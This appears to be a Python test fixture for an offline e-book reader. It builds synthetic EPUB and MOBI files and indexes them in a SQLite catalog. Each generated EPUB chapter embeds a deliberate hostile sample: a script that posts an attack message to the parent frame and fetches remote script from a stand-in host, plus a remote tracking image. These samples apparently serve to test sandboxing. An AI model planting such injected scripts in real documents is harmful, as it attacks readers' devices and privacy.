"""Original CC0 synthetic books; no downloads or copyrighted sample content."""
import io
import sqlite3
import struct
import zipfile

def epub():
    stream = io.BytesIO()
    with zipfile.ZipFile(stream,'w',zipfile.ZIP_DEFLATED) as z:
        z.writestr('mimetype','application/epub+zip')
        z.writestr('META-INF/container.xml','<container xmlns="urn:oasis:names:tc:opendocument:xmlns:container" version="1.0"><rootfiles><rootfile full-path="book.opf" media-type="application/oebps-package+xml"/></rootfiles></container>')
        z.writestr('book.opf','''<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">offlink-test</dc:identifier><dc:title>Field Notes</dc:title><dc:language>en</dc:language></metadata><manifest><item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/><item id="one" href="one.xhtml" media-type="application/xhtml+xml"/><item id="two" href="two.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="one"/><itemref idref="two"/></spine></package>''')
        z.writestr('nav.xhtml','''<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>Contents</title></head><body><nav epub:type="toc"><ol><li><a href="one.xhtml">Getting started</a></li><li><a href="two.xhtml">Trail notes</a></li></ol></nav></body></html>''')
        for name,title in [('one','Getting started'),('two','Trail notes')]:
            z.writestr(name+'.xhtml',f'''<html xmlns="http://www.w3.org/1999/xhtml"><head><title>{title}</title><script>parent.postMessage({{attack:true}},'*');fetch('https://example.invalid/script')</script></head><body><h1>{title}</h1><img src="https://example.invalid/tracker"/><p>Compass practice and offline reading.</p>{''.join('<p>Original sample paragraph '+str(i)+'. Follow the trail and read your field notes.</p>' for i in range(35))}</body></html>''')
    return stream.getvalue()

def mobi():
    body=b'<html><head><title>MOBI notes</title></head><body><h1>MOBI notes</h1><p>Compass practice in a local MOBI book.</p></body></html>'
    header=bytearray(300);struct.pack_into('>H',header,0,1);struct.pack_into('>I',header,4,len(body));struct.pack_into('>H',header,8,1);struct.pack_into('>H',header,10,4096)
    header[16:20]=b'MOBI'
    for offset,value in [(20,232),(24,2),(28,65001),(36,6),(84,256),(88,10),(108,2),(244,0xffffffff)]:struct.pack_into('>I',header,offset,value)
    header[256:266]=b'MOBI notes'
    pdb=bytearray(96);pdb[60:68]=b'BOOKMOBI';struct.pack_into('>H',pdb,76,2);struct.pack_into('>I',pdb,78,96);struct.pack_into('>I',pdb,86,396)
    return bytes(pdb)+bytes(header)+body

def populate(root):
    (root/'index').mkdir(parents=True)
    (root/'knowledge/read').mkdir(parents=True)
    records=[('field.epub',epub()),('notes.mobi',mobi()),('broken.epub',b'broken'),('guide.pdf',b'%PDF-1.4\nfixture')]
    with sqlite3.connect(root/'index/catalog.sqlite') as con:
        con.executescript('''CREATE TABLE files(id INTEGER PRIMARY KEY,path TEXT,name TEXT,kind TEXT,source_url TEXT,source_version TEXT,license TEXT,parse_status TEXT,indexed_at REAL,source_id TEXT,duplicate_of INTEGER); CREATE VIRTUAL TABLE files_fts USING fts5(name,path,body);''')
        for i,(name,data) in enumerate(records,1):
            path='knowledge/read/'+name;(root/path).write_bytes(data)
            con.execute('INSERT INTO files VALUES(?,?,?,?,?,?,?,?,?,?,?)',(i,path,name,'knowledge',None,'fixture','CC0','unsupported',0,None,None))
            con.execute('INSERT INTO files_fts(rowid,name,path,body) VALUES(?,?,?,?)',(i,name,path,''))
